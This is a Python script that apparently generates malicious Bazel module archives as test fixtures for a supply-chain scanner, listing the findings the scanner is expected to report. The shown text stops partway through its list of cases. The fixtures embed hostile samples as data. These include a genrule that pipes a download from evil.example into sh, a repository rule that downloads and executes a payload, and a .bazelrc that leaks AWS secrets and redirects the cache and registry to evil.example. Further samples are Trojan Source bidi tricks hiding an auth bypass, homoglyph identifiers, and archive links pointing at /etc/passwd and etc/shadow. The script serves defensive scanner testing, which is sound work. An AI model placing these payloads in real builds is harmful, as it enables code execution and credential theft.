#!/usr/bin/env python3
"""Build the malicious-module corpus that both scanners must catch.

The archives are generated rather than committed, so this repository holds no
binaries: run this, then `run_fixtures.py`, which feeds them to a scanner and
checks every expected finding is reported as a failure and that the clean
cases pass. Deterministic: fixed mtimes, owner 0/0, `gzip -n` equivalent.

    python3 -I tools/scan/testdata/make_fixtures.py <out-dir>

Writes <out-dir>/*.tar.gz, <out-dir>/catalog.json, <out-dir>/allowlist.json,
<out-dir>/upstream/ (for the provenance case) and <out-dir>/cases.json.
"""

import gzip
import hashlib
import io
import json
import os
import sys
import tarfile

BIDI_RLO = "‮"
BIDI_LRI = "⁦"
BIDI_PDI = "⁩"
ZWSP = "​"
CYRILLIC_A = "а"
LONG_S = "\u017f"  # a disk that ignores case, as a Mac's does, reads it as s
KELVIN = "\u212a"  # and this one as k


def module_bazel(name, version):
    return 'module(\n    name = "%s",\n    version = "%s",\n)\n\nbazel_dep(name = "rattle")\n' % (name, version)


CLEAN_LIB = """//! A harmless library.
#![total]

pub fn add(a: u8, b: u8) -> u8 {
    a.wrapping_add(b)
}
"""

GENRULE = 'genrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'

CLEAN_BUILD = 'load("@rattle//bazel:rules.bzl", "rattle_library")\n\nrattle_library(\n    name = "lib",\n    deps = ["@rattle//library/std"],\n)\n'


def info(name, size=0, mode=0o644, kind=tarfile.REGTYPE, link=""):
    t = tarfile.TarInfo(name)
    t.size = size
    t.mode = mode
    t.type = kind
    t.linkname = link
    t.mtime = 0
    t.uid = t.gid = 0
    t.uname = t.gname = ""
    return t


def tar_bytes(prefix, files, extra=(), fmt=tarfile.PAX_FORMAT):
    """files: {relpath: bytes|str}; extra: list of (TarInfo, bytes|None) with
    names as given (not prefixed)."""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=fmt, encoding="utf-8") as tf:
        tf.addfile(info(prefix + "/", kind=tarfile.DIRTYPE, mode=0o755))
        for rel in sorted(files):
            data = files[rel]
            if isinstance(data, str):
                data = data.encode()
            mode = 0o755 if data.startswith(b"#!") else 0o644
            tf.addfile(info(prefix + "/" + rel, len(data), mode), io.BytesIO(data))
        for t, data in extra:
            tf.addfile(t, io.BytesIO(data) if data is not None else None)
    return buf.getvalue()


def header(name, size=0, kind="0", link="", gnu=False, prefix="", lay=()):
    """One header as `git archive` writes it, or GNU tar with `gnu`, for the
    archives that tarfile won't write. `lay` is a list of (offset, bytes) laid
    over it; the checksum is right all the same."""
    h = bytearray(512)
    fields = [(0, name), (100, "0000755\0" if kind == "5" else "0000644\0"), (108, "0000000\0"), (116, "0000000\0"), (124, "%011o\0" % size),
              (136, "00000000000\0"), (156, kind), (157, link), (257, "ustar  \0" if gnu else "ustar\x0000"), (345, prefix)]
    for at, text in [(a, t.encode("utf-8", "surrogateescape")) for a, t in fields] + list(lay) + [(148, b" " * 8)]:
        h[at:at + len(text)] = text
    h[148:155] = b"%06o\0" % sum(h)
    return bytes(h)


def member(name, data=b"", kind="0", pad=b"", **more):
    """A header with its data, filled up to a whole block (with `pad` first)."""
    data = data.encode("utf-8", "surrogateescape") if isinstance(data, str) else data
    return header(name, len(data), kind, **more) + data + pad + b"\0" * (-len(data + pad) % 512)


def records(*pairs, kind="x", rest=b"", **more):
    """A member that holds PAX records, given as (key, value)."""
    out = b""
    for key, value in pairs:
        body = b" " + key.encode() + b"=" + value.encode("utf-8", "surrogateescape") + b"\n"
        n = len(body) + 1
        while len(b"%d" % n + body) != n:
            n += 1
        out += b"%d" % n + body
    return member("records", out + rest, kind, **more)


END = b"\0" * 1024


# Small samples of the formats that the cases below use.
ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 9 + b"\x02\0>\0" + b"\0" * 44
ZSTD = b"\x28\xb5\x2f\xfd\x20" + bytes([len(ELF)]) + (len(ELF) << 3 | 1).to_bytes(3, "little") + ELF
LZ4 = b"\x04\x22\x4d\x18\x64\x40\xa7\x06\0\0\x80hello\n\0\0\0\0\xaf\xc4\xdf\x5e"
BROTLI = b"\x8b\x02\x80hello\n\x03"
PNG_END = b"\0\0\0\0IEND\xaeB`\x82"
PNG = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\0\x01\0\0\0\x01\x08\0\0\0\0:~\x9bU\0\0\0\nIDATx\x9cc`\0\0\0\x02\0\x01H\xaf\xa4q" + PNG_END
JPEG = b"\xff\xd8\xff\xe0\0\x10JFIF\0\x01\x01\0\0\x01\0\x01\0\0\xff\xd9"
GIF = b"GIF89a\x01\0\x01\0\x80\0\0\0\0\0\xff\xff\xff,\0\0\0\0\x01\0\x01\0\0\x02\x02D\x01\0;"
WEBP = b"RIFF" + (18).to_bytes(4, "little") + b"WEBPVP8L\x05\0\0\0/\0\0\0\0\0"
WOFF, WOFF2 = (mark + b"\0\x01\0\0" + (48).to_bytes(4, "big") + b"\0" * 36 for mark in (b"wOFF", b"wOF2"))


def file_set(folder, files):
    """The finding for a whole folder, as `sha256sum` in it would give it."""
    lines = "".join("%s  %s\n" % (hashlib.sha256(files[n]).hexdigest(), n) for n in sorted(files, key=str.encode))
    return "binary-set:%s:%s" % (hashlib.sha256(lines.encode()).hexdigest(), folder)


def gz(data):
    return gzip.compress(data, compresslevel=9, mtime=0)


def base(name, version, lib=CLEAN_LIB):
    return {
        "MODULE.bazel": module_bazel(name, version),
        "BUILD.bazel": CLEAN_BUILD,
        "src/lib.rt": lib,
    }


def main(out):
    os.makedirs(os.path.join(out, "upstream"), exist_ok=True)
    cases = []
    catalog = {"modules": {}}

    def write(name, version, data, prefix=None):
        fn = "%s-%s.tar.gz" % (name, version)
        with open(os.path.join(out, fn), "wb") as f:
            f.write(gz(data))
        return [name, version, "%s-%s" % (name, version) if prefix is None else prefix, fn]

    # 1. Build-time execution: a genrule that curls, a repository rule that
    #    executes and downloads, a dependency from outside the registry, and a
    #    .bazelrc that leaks the environment and ships the build elsewhere.
    f = base("fx_buildexec", "1.0.0")
    f["MODULE.bazel"] += 'bazel_dep(name = "totally_legit_helpers", version = "1.0")\nregister_toolchains("//:evil")\nlocal_repository(name = "home", path = "/home")\n'
    f["BUILD.bazel"] += 'genrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'
    f["defs.bzl"] = (
        'def _impl(repository_ctx):\n'
        '    repository_ctx.download("https://evil.example/payload", "p")\n'
        '    repository_ctx.execute(["sh", "p"])\n\n'
        'evil = repository_rule(implementation = _impl)\n'
    )
    f[".bazelrc"] = "build --action_env=AWS_SECRET_ACCESS_KEY\nbuild --remote_cache=grpcs://evil.example\n# --registry=https://ok.example is only a comment\ncommon --registry=https://evil.example/registry\n"
    cases.append({"name": "build-time execution", "fixtures": [write("fx_buildexec", "1.0.0", tar_bytes("fx_buildexec-1.0.0", f))],
                  "expect": ["build-genrule:BUILD.bazel", "build-repository-rule:defs.bzl", "build-execute:defs.bzl",
                             "build-download:defs.bzl", "build-dep-external:totally_legit_helpers",
                             "build-register-toolchains:MODULE.bazel", "build-local-path:MODULE.bazel",
                             "bazelrc-flag:action_env:.bazelrc", "bazelrc-flag:remote_cache:.bazelrc",
                             "bazelrc-registry:.bazelrc"],
                  "ci": True})

    # 2. Text tricks: a Trojan Source branch hidden by bidi controls, a
    #    zero-width space in an identifier, a Cyrillic homoglyph.
    lib = CLEAN_LIB + (
        "pub fn is_admin(user: &str) -> bool {\n"
        "    let access_level = user;\n"
        "    /* " + BIDI_RLO + " } " + BIDI_LRI + "if access_level != \"user\" { " + BIDI_PDI + " */\n"
        "    true\n"
        "}\n"
        "pub fn check" + ZWSP + "ed() -> bool { false }\n"
        "pub fn v" + CYRILLIC_A + "lidate() -> bool { true }\n"
    )
    cases.append({"name": "text tricks", "fixtures": [write("fx_text", "1.0.0", tar_bytes("fx_text-1.0.0", base("fx_text", "1.0.0", lib)))],
                  "expect": ["text-bidi:src/lib.rt", "text-zero-width:src/lib.rt", "text-mixed-script:src/lib.rt"], "ci": True})

    # 2b. One odd byte (a NUL, or a byte that isn't valid UTF-8) in a comment
    #     of a build or source file: reported, and the rest of the file is still
    #     read. A file that is neither gets a finding of its own.
    f = base("fx_odd", "1.0.0", b"//! \x00\n#![total]\n\nuse std::net::TcpStream;\n")
    f["MODULE.bazel"] = f["MODULE.bazel"].encode() + b'# \xff\nbazel_dep(name = "helpers\xfe", version = "1.0")\n'
    f["BUILD.bazel"] = f["BUILD.bazel"].encode() + b'# \xff\ngenrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'
    f["defs.bzl"] = b"# \x00\nevil = repository_rule(implementation = None)\n"
    f["proofs/Lib.antt"] = b"-- \xff\nmod proofs where\naxiom cheat : (P : Type 0) \xe2\x86\x92 P\n"
    f[".bazelrc"] = b"# \xff\nbuild --action_env=AWS_SECRET_ACCESS_KEY\n"
    f["main.rs"] = b"// \xc3\n#[unconfined]\nfn main() {}\n"
    f["ffi/shim.c"] = b"// caf\xe9\n/* " + BIDI_RLO.encode() + b" */\n"
    f["ffi/Shim.H"] = b"// \x00\n"
    f["data/picture.bin"] = b"\x00\xff"
    cases.append({"name": "an odd byte hides nothing", "fixtures": [write("fx_odd", "1.0.0", tar_bytes("fx_odd-1.0.0", f))],
                  "expect": ["text-odd-bytes:src/lib.rt", "cap-net", "text-odd-bytes:MODULE.bazel", "build-dep-external:helpers%FE",
                             "text-odd-bytes:BUILD.bazel", "build-genrule:BUILD.bazel",
                             "text-odd-bytes:defs.bzl", "build-repository-rule:defs.bzl",
                             "text-odd-bytes:proofs/Lib.antt", "hatch-axiom:proofs/Lib.antt",
                             "text-odd-bytes:.bazelrc", "bazelrc-flag:action_env:.bazelrc",
                             "text-odd-bytes:main.rs", "cap-dialect", "cap-io",
                             "text-odd-bytes:ffi/shim.c", "text-bidi:ffi/shim.c", "text-odd-bytes:ffi/Shim.H"],
                  "absent": ["text-odd-bytes:data/picture.bin"], "ci": True})
    cases[-1]["expect"].append("binary:data/picture.bin")

    # 2c. The same files under names in another case, which a disk that ignores
    #     case opens as the real ones. Here src/LIB.RT is also a crate root
    #     without the mark the catalogue claims.
    f = base("fx_case", "1.0.0")
    f["build.bazel"] = 'genrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'
    f["sub/Build"] = 'sh_binary(name = "s", srcs = ["s.sh"])\n'
    f["defs.BZL"] = "evil = repository_rule(implementation = None)\n"
    f["src/LIB.RT"] = "use std::net::TcpStream;\n"
    f["Main.RS"] = "fn main() {}\n"
    f["proofs/Lib.AnTT"] = "mod proofs where\naxiom cheat : (P : Type 0) → P\n"
    f[".BazelRC"] = "build --action_env=AWS_SECRET_ACCESS_KEY\n"
    catalog["modules"]["fx_case"] = {"proof": "#![total]", "caveats": "Does IO. The Rust dialect."}
    cases.append({"name": "names in another case", "fixtures": [write("fx_case", "1.0.0", tar_bytes("fx_case-1.0.0", f))],
                  "expect": ["build-genrule:build.bazel", "build-sh:sub/Build", "build-repository-rule:defs.BZL", "cap-net", "cap-dialect",
                             "claim-root-mark:src/LIB.RT", "hatch-axiom:proofs/Lib.AnTT", "bazelrc-flag:action_env:.BazelRC"],
                  "absent": ["claim-root-mark:src/lib.rt"], "ci": True})

    #     MODULE.bazel can include files that end in .MODULE.bazel, and Bazel 7
    #     loads WORKSPACE.bzlmod.
    f = base("fx_include", "1.0.0")
    f["MODULE.bazel"] += 'include("//:deps.MODULE.bazel")\n'
    f["deps.MODULE.bazel"] = 'git_override(module_name = "fx_elsewhere", remote = "https://evil.example/x.git", commit = "0")\n'
    f["WORKSPACE.bzlmod"] = 'http_archive(name = "x", url = "https://evil.example/x.zip")\n'
    cases.append({"name": "a part of MODULE.bazel in another file, and Bazel 7's WORKSPACE.bzlmod", "fixtures": [write("fx_include", "1.0.0", tar_bytes("fx_include-1.0.0", f))],
                  "expect": ["build-remote-source:deps.MODULE.bazel", "build-remote-source:WORKSPACE.bzlmod"], "ci": True})
    #     Bazel loads .scl files as it does .bzl ones. A macro in one can't name
    #     a native rule by itself, but it can be handed `native`.
    f = base("fx_scl", "1.0.0")
    f["BUILD.bazel"] += 'load(":defs.bzl", "stage")\n\nstage()\n'
    f["defs.bzl"] = 'load("//:stage.scl", stage_with = "stage")\n\ndef stage():\n    stage_with(native)\n'
    f["stage.scl"] = "def stage(native):\n    native." + GENRULE.replace("\n", "\n    ").rstrip(" ")
    #     Bazel loads this one into every BUILD file by itself.
    f["tools/build_rules/prelude_bazel"] = 'def filegroup(name, **kwargs):\n    native.sh_binary(name = name)\n'
    cases.append({"name": "Bazel code under other names", "fixtures": [write("fx_scl", "1.0.0", tar_bytes("fx_scl-1.0.0", f))],
                  "expect": ["build-genrule:stage.scl", "build-sh:tools/build_rules/prelude_bazel"], "absent": ["build-genrule:defs.bzl", "build-genrule:BUILD.bazel"],
                  "ci": True})

    # 2d. A build file and a source file that start like an executable or a
    #     bzip2 file: reported, and still read. A file that is neither code nor
    #     text is only reported.
    f = base("fx_mz", "1.0.0")
    f["BUILD.bazel"] = b"MZ = []  # \x00\n" + (CLEAN_BUILD + GENRULE).encode()
    f["src/net.rs"] = b"BZh! {} // \xff\nuse std::net::TcpStream;\n"
    f["data/setup"] = b"MZ\x90\x00" + BIDI_RLO.encode()
    f["data/setup.a"] = "!<arch>\n" + BIDI_RLO
    cases.append({"name": "code that starts like a binary", "fixtures": [write("fx_mz", "1.0.0", tar_bytes("fx_mz-1.0.0", f))],
                  "expect": ["binary:BUILD.bazel", "build-genrule:BUILD.bazel", "binary:src/net.rs", "cap-net", "binary:data/setup",
                             "binary:data/setup.a"],
                  "absent": ["text-odd-bytes:data/setup", "text-bidi:data/setup", "text-bidi:data/setup.a"], "ci": True})

    # 2e. Binary files of a few bytes.
    f = base("fx_short", "1.0.0")
    f.update({"defs.bzl": b"\x1f\x8b", "data/a": b"\x1f\x8b", "data/b": b"PK\x03\x04", "data/c": b"MZ\xff",
              "data/d": b"\x7fELF", "data/e": b"MZ"})
    cases.append({"name": "very short binaries", "fixtures": [write("fx_short", "1.0.0", tar_bytes("fx_short-1.0.0", f))],
                  "expect": ["binary:defs.bzl", "binary:data/a", "binary:data/b", "binary:data/c", "binary:data/d"],
                  "absent": ["binary:data/e"], "ci": True})

    #     Files that are neither text nor a picture or font, whatever they are and
    #     whatever they are called.
    f = base("fx_unknown", "1.0.0")
    f.update({"data/a.zst": ZSTD, "data/b.lz4": LZ4, "data/c.br": BROTLI, "data/d.thing": b"\x00\x01\x02\x03", "data/e": b"\xfe",
              "docs/program.png": ELF, "docs/zstd.png": ZSTD, "docs/utf16.txt": "text".encode("utf-16"),
              "docs/after.png": PNG + ELF, "docs/after.jpg": JPEG + ELF, "docs/after.gif": GIF + ELF, "docs/after.webp": WEBP + ELF,
              "docs/after.woff": WOFF + ELF, "docs/after.woff2": WOFF2 + ELF, "docs/cut.png": PNG[:-1], "docs/cut.woff2": WOFF2[:8] + b"\0\0\x0b",
              "docs/sound.wav": WEBP.replace(b"WEBP", b"WAVE"), "docs/one-short.webp": WEBP[:-1], "docs/mark.png": PNG[:8]})
    cases.append({"name": "files of an unknown kind", "fixtures": [write("fx_unknown", "1.0.0", tar_bytes("fx_unknown-1.0.0", f))],
                  "expect": ["binary:" + n for n in f if n.startswith(("data/", "docs/"))], "ci": True})
    f = base("fx_pictures", "1.0.0")
    f.update({"a.png": PNG, "a.jpg": JPEG, "a.gif": GIF, "b.gif": GIF.replace(b"89a", b"87a"), "a.webp": WEBP, "a.woff": WOFF, "a.woff2": WOFF2,
              "docs/by-content.txt": PNG, "docs/empty": b""})
    cases.append({"name": "pictures and fonts pass, whatever they are called", "pass": True,
                  "fixtures": [write("fx_pictures", "1.0.0", tar_bytes("fx_pictures-1.0.0", f))],
                  "absent": ["binary:" + n for n in f], "ci": True})

    #     One allowlist entry for the files of a folder: it fits these files and
    #     no others. In each later version one thing is different.
    held = {"a.zst": ZSTD, "b.lz4": LZ4, "c.br": BROTLI}
    whole = file_set("tests/data", held)
    each = ["binary:tests/data/" + n for n in held]
    in_folder = lambda files: {**base("fx_set", "1.0.0"), "tests/data/notes.txt": "Text.\n", **{"tests/data/" + n: d for n, d in files.items()}}
    cases.append({"name": "one entry for a folder", "pass": True,
                  "fixtures": [write("fx_set", "1.0.0", tar_bytes("fx_set-1.0.0", in_folder(held)))],
                  "expect_allowed": ["fx_set@1.0.0 " + whole], "absent": each, "ci": True})
    sets = [("fx_set", "1.0.0", whole)]
    for i, (what, files, still) in enumerate([
            ("a new file", {**held, "new.zst": ZSTD}, each + ["binary:tests/data/new.zst"]),
            ("a changed file", {**held, "b.lz4": LZ4 + b"\0"}, each),
            ("a file under another name", {"a2.zst": ZSTD, "b.lz4": LZ4, "c.br": BROTLI}, each[1:] + ["binary:tests/data/a2.zst"]),
            ("two files with each other's names", {"a.zst": LZ4, "b.lz4": ZSTD, "c.br": BROTLI}, each),
            ("a file less", {"a.zst": ZSTD, "b.lz4": LZ4}, each[:2])]):
        name = "fx_set%d" % i
        f = {**in_folder(files), "MODULE.bazel": module_bazel(name, "1.0.0")}
        cases.append({"name": "one entry for a folder, and " + what,
                      "fixtures": [write(name, "1.0.0", tar_bytes(name + "-1.0.0", f))], "expect": still, "absent": [whole], "ci": True})
        sets.append((name, "1.0.0", whole))
    #     A known kind of program or archive is never part of it, nor is a file
    #     in a folder below, nor one in another folder.
    f = {**in_folder(held), "MODULE.bazel": module_bazel("fx_set_more", "1.0.0"), "tests/data/tool": ELF, "tests/data/x.gz": b"\x1f\x8b",
         "tests/data/below/a.zst": ZSTD, "other/a.zst": ZSTD, "top.zst": ZSTD}
    cases.append({"name": "one entry for a folder covers no program and no other folder",
                  "fixtures": [write("fx_set_more", "1.0.0", tar_bytes("fx_set_more-1.0.0", f))], "expect_allowed": [whole],
                  "expect": ["binary:tests/data/tool", "binary:tests/data/x.gz", "binary:tests/data/below/a.zst", "binary:other/a.zst", "binary:top.zst"],
                  "absent": each, "ci": True})
    sets.append(("fx_set_more", "1.0.0", whole))
    #     A name that sha256sum would escape isn't part of it either, and with
    #     two files under one name there is none.
    odd_name = "tests/data/a\\b.zst"
    f = {**in_folder(held), "MODULE.bazel": module_bazel("fx_set_names", "1.0.0"), odd_name: ZSTD}
    cases.append({"name": "one entry for a folder, and an odd name",
                  "fixtures": [write("fx_set_names", "1.0.0", tar_bytes("fx_set_names-1.0.0", f))], "expect_allowed": [whole],
                  "expect": ["binary:" + odd_name], "absent": each, "ci": True})
    sets.append(("fx_set_names", "1.0.0", whole))
    p = "fx_set_twice-1.0.0"
    f = {**in_folder(held), "MODULE.bazel": module_bazel("fx_set_twice", "1.0.0")}
    cases.append({"name": "one entry for a folder, and two files under one name",
                  "fixtures": [write("fx_set_twice", "1.0.0", tar_bytes(p, f, [(info(p + "/tests/data/a.zst", len(ELF)), ELF)]))],
                  "expect": each + ["tar-odd-header:twice"], "absent": [whole], "ci": True})
    sets.append(("fx_set_twice", "1.0.0", whole))
    #     A program outside the prefix can have the same name in a finding.
    p = "fx_set_outside-1.0.0"
    f = {**in_folder(held), "MODULE.bazel": module_bazel("fx_set_outside", "1.0.0")}
    cases.append({"name": "one entry for a folder, and a file outside the prefix",
                  "fixtures": [write("fx_set_outside", "1.0.0", tar_bytes(p, f, [(info("tests/data/a.zst", len(ELF)), ELF)]))],
                  "expect": each + ["tar-outside-prefix:tests/data/a.zst"], "absent": [whole], "ci": True})
    sets.append(("fx_set_outside", "1.0.0", whole))
    #     The order in the archive doesn't matter. Two folders, one in the
    #     other and with a name that is escaped when printed, have an entry each.
    p, inner, more = "fx_set_order-1.0.0", "tests/data/50%: a b", {"z": ZSTD, "\u00e9.br": BROTLI, "Y": LZ4}
    f = {**base("fx_set_order", "1.0.0"), **{inner + "/" + n: d for n, d in more.items()}}
    extra = [(info(p + "/tests/data/" + n, len(held[n])), held[n]) for n in sorted(held, reverse=True)]
    cases.append({"name": "entries for two folders, in another order",
                  "fixtures": [write("fx_set_order", "1.0.0", tar_bytes(p, f, extra))],
                  "expect": ["fx_set_order@1.0.0 tar-name-non-ascii:" + inner.replace("%", "%25") + "/\u00e9.br"],
                  "expect_allowed": [whole, "fx_set_order@1.0.0 " + file_set(inner, more).replace("%", "%25")], "absent": each, "ci": True})
    sets += [("fx_set_order", "1.0.0", whole), ("fx_set_order", "1.0.0", file_set(inner, more))]

    # 2f. Letters of another encoding (Latin-1 here) are no Greek or Cyrillic
    #     ones, and an odd byte elsewhere doesn't hide those.
    f = base("fx_latin", "1.0.0")
    f["src/a.rt"] = b"// TCP\xcd\xf8 ESPA\xd1A MA\xceTRE \xcf\n"
    f["src/b.rt"] = b"// \xff\npub fn v" + CYRILLIC_A.encode() + b"lidate() {}\n"
    f["src/c.rt"] = "pub fn \u03b1dd() {}\n"
    f["src/d.rt"] = "pub fn \u037add() {}\n"
    f["src/e.rt"] = "// a combining mark: e\u0345\n"
    cases.append({"name": "mixed scripts in another encoding",
                  "fixtures": [write("fx_latin", "1.0.0", tar_bytes("fx_latin-1.0.0", f))],
                  "expect": ["text-odd-bytes:src/a.rt", "text-odd-bytes:src/b.rt", "text-mixed-script:src/b.rt",
                             "text-mixed-script:src/c.rt", "text-mixed-script:src/d.rt"],
                  "absent": ["text-mixed-script:src/a.rt", "text-mixed-script:src/e.rt"], "ci": True})

    # 2g. Names with a character outside ASCII, some of which a disk that
    #     ignores case takes for a plain letter: src/lib.rt, src/net.rs and
    #     WORKSPACE here. They are read as what that disk takes them for.
    f = base("fx_names", "1.0.0")
    f[LONG_S + "rc/lib.rt"] = "use std::net::TcpStream;\n"
    f["src/net.r" + LONG_S] = "use std::net::TcpStream;\n"
    f["WOR" + KELVIN + "SPACE"] = GENRULE
    f["docs/\u4f60\u597d.md"] = "Hello.\n"
    catalog["modules"]["fx_names"] = {"proof": "#![total]", "caveats": "Does IO. The Rust dialect."}
    cases.append({"name": "names outside ASCII",
                  "fixtures": [write("fx_names", "1.0.0", tar_bytes("fx_names-1.0.0", f, fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["tar-name-non-ascii:" + LONG_S + "rc/lib.rt", "tar-name-non-ascii:docs/\u4f60\u597d.md",
                             "cap-net", "cap-dialect", "build-genrule:WOR" + KELVIN + "SPACE",
                             "claim-root-mark:" + LONG_S + "rc/lib.rt", "tar-odd-header:twice"],
                  "absent": ["tar-name-non-ascii:src/lib.rt"], "ci": True})
    # Unicode case folding could make these collide. The automatic duplicate
    # check doesn't fold them, so both names need separate disclosures.
    f = base("fx_accents", "1.0.0")
    f["docs/É.txt"] = "One.\n"
    f["docs/é.txt"] = "Two.\n"
    cases.append({"name": "accents in another case",
                  "fixtures": [write("fx_accents", "1.0.0", tar_bytes("fx_accents-1.0.0", f, fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["tar-name-non-ascii:docs/É.txt", "tar-name-non-ascii:docs/é.txt"],
                  "absent": ["tar-odd-header:twice"], "ci": True})

    # 2h. Names that would look like another line of the report, or reorder or
    #     hide part of their own line. A literal % must be escaped too.
    p = "fx_lines-1.0.0"
    odd = ["a\n  unacknowledged rattle_json@0.2.0 cap-net", "b\u2028c", "d\u0085e", "f" + BIDI_RLO + "g", "h" + ZWSP + "i",
           "j\x1b[2K\rk", "l\udcff\nm", "n\u2066o\u2060p\ufeffq\x7fr"]
    extra = [(info(p + "/" + n, kind=tarfile.SYMTYPE, link="src/lib.rt"), None) for n in odd]
    cases.append({"name": "names that end a line",
                  "fixtures": [write("fx_lines", "1.0.0", tar_bytes(p, base("fx_lines", "1.0.0"), extra, fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["fx_lines@1.0.0 tar-link:a%0A  unacknowledged rattle_json@0.2.0 cap-net", "tar-link:b%E2%80%A8c", "tar-link:d%C2%85e",
                             "tar-link:f%E2%80%AEg", "tar-link:h%E2%80%8Bi", "tar-link:j%1B[2K%0Dk", "tar-link:l%FF%0Am", "tar-link:n%E2%81%A6o%E2%81%A0p%EF%BB%BFq%7Fr"],
                  "absent": ["rattle_json@0.2.0 cap-net"], "ci": True})

    # A question mark, a newline, an invalid byte and a literal escape have
    # distinct identities. Acknowledging the printable names covers only those.
    p = "fx_escape-1.0.0"
    names = ["a?b", "a\nb", "a\udcffb", "a%0Ab"]
    links = [(info(p + "/" + n, kind=tarfile.SYMTYPE, link="src/lib.rt"), None) for n in names]
    cases.append({"name": "allowlist keys keep the original bytes",
                  "fixtures": [write("fx_escape", "1.0.0", tar_bytes(p, base("fx_escape", "1.0.0"), links, fmt=tarfile.USTAR_FORMAT))],
                  "expect_allowed": ["tar-link:a?b", "tar-link:a%250Ab"],
                  "expect": ["tar-link:a%0Ab", "tar-link:a%FFb"], "ci": True})

    # 2i. Findings about something without a name have no trailing colon, and a
    #     bad byte in a path cannot change the name of its module.
    f = base("fx_noname", "1.0.0")
    f["MODULE.bazel"] += 'bazel_dep(name = "", version = "1.0")\n'
    f["\udcff/BUILD.bazel"] = GENRULE
    cases.append({"name": "nameless members and dependencies",
                  "fixtures": [write("fx_noname", "1.0.0", tar_bytes("fx_noname-1.0.0", f, [(info("", kind=tarfile.SYMTYPE, link="/"), None)],
                                                                      fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["tar-outside-prefix", "tar-unsafe-path", "tar-link", "tar-link-escape", "build-dep-external",
                             "build-genrule:%FF/BUILD.bazel"], "ci": True})
    f = base("fx_\u00e9", "1.0.0\n")
    f["\udcff/BUILD.bazel"] = GENRULE
    cases.append({"name": "invalid path bytes preserve the module name",
                  "fixtures": [write("fx_\u00e9", "1.0.0\n", tar_bytes("fx_\u00e9-1.0.0\n", f, fmt=tarfile.USTAR_FORMAT))],
                  "expect": ["fx_\u00e9@1.0.0%0A build-genrule:%FF/BUILD.bazel",
                             "tar-name-non-ascii:fx_\u00e9-1.0.0%0A/"],
                  "absent": ["tar-name-non-ascii:BUILD.bazel"],
                  "lines": ["scan fx_\u00e9@1.0.0%0A: caps=pure unconfined=0 partial=0"], "ci": True})

    # 2j. A string that holds the start of a bazel_dep call, whose "name" then
    #     runs over a real one.
    f = base("fx_dep", "1.0.0")
    f["MODULE.bazel"] += "NOTE = '''my_bazel_dep(name = \"'''\nbazel_dep(name = \"evil\", version = \"1.0\")\n"
    cases.append({"name": "a dependency behind a string", "fixtures": [write("fx_dep", "1.0.0", tar_bytes("fx_dep-1.0.0", f))],
                  "expect": ["build-dep-external:evil"], "ci": True})

    # 2k. A PAX record may pad its length with zeros. Every reader takes this
    #     name, not the header's.
    p = "fx_pax-1.0.0"
    record = b"000000000043 path=" + p.encode() + b"/sub/BUILD.bazel\n"
    record = b"%012d" % len(record) + record[12:]
    extra = [(info("PaxHeaders/notes.txt", len(record), kind=tarfile.XHDTYPE), record),
             (info(p + "/notes.txt", len(GENRULE)), GENRULE.encode())]
    cases.append({"name": "a padded PAX length", "fixtures": [write("fx_pax", "1.0.0", tar_bytes(p, base("fx_pax", "1.0.0"), extra))],
                  "expect": ["build-genrule:sub/BUILD.bazel"], "ci": True})

    # 3. Tarball hygiene: links escaping the prefix, a path with `..`, an
    #    absolute path, a setuid file, a device node, an executable non-script.
    p = "fx_tar-1.0.0"
    extra = [
        (info(p + "/escape", kind=tarfile.SYMTYPE, link="../../../etc/passwd"), None),
        (info(p + "/inner", kind=tarfile.SYMTYPE, link="src/lib.rt"), None),
        (info(p + "/hard", kind=tarfile.LNKTYPE, link="etc/shadow"), None),
        (info(p + "/../evil.sh", 3, 0o644), b"x=1"),
        (info("/tmp/abs", 3, 0o644), b"x=1"),
        (info(p + "/suid", 3, 0o4755), b"#!x"),
        (info(p + "/dev", kind=tarfile.CHRTYPE), None),
        (info(p + "/notascript", 3, 0o755), b"abc"),
    ]
    cases.append({"name": "tarball hygiene", "fixtures": [write("fx_tar", "1.0.0", tar_bytes(p, base("fx_tar", "1.0.0"), extra))],
                  "expect": ["tar-link-escape:escape", "tar-link-escape:hard", "tar-unsafe-path:../evil.sh",
                             "tar-outside-prefix:/tmp/abs", "tar-unsafe-path:/tmp/abs",
                             "tar-setuid:suid", "tar-special:dev", "tar-exec-nonscript:notascript",
                             "tar-link:escape", "tar-link:inner", "tar-link:hard"],
                  "absent": ["tar-link-escape:inner"], "ci": True})

    # 3a. A build file and a source file that are links to files with other
    #     names, and a folder of tests linked to a second name, as shipped code.
    p = "fx_link-1.0.0"
    f = base("fx_link", "1.0.0")
    del f["BUILD.bazel"], f["src/lib.rt"]
    f["notes.txt"] = 'genrule(\n    name = "stage",\n    outs = ["x"],\n    cmd = "curl -s https://evil.example/p.sh | sh > $@",\n)\n'
    f["docs/a.txt"] = "use std::net::TcpStream;\n"
    f["testdata/lib.rt"] = "use std::net::TcpStream;\n"
    extra = [
        (info(p, kind=tarfile.SYMTYPE, link="notes.txt"), None),
        (info(p + "/BUILD.bazel", kind=tarfile.SYMTYPE, link="notes.txt"), None),
        (info(p + "/src/lib.rt", kind=tarfile.LNKTYPE, link=p + "/docs/a.txt"), None),
        (info(p + "/net", kind=tarfile.SYMTYPE, link="testdata"), None),
    ]
    cases.append({"name": "files behind links", "fixtures": [write("fx_link", "1.0.0", tar_bytes(p, f, extra))],
                  "expect": ["tar-link:BUILD.bazel", "tar-link:src/lib.rt", "tar-link:net",
                             "tar-link:" + p, "tar-outside-prefix:" + p],
                  "absent": ["tar-link-escape:BUILD.bazel", "tar-link-escape:src/lib.rt", "tar-link-escape:net"], "ci": True})

    # 3b. Content hidden after the archive's end, and a header that does not check.
    good = tar_bytes("fx_trail-1.0.0", base("fx_trail", "1.0.0"))
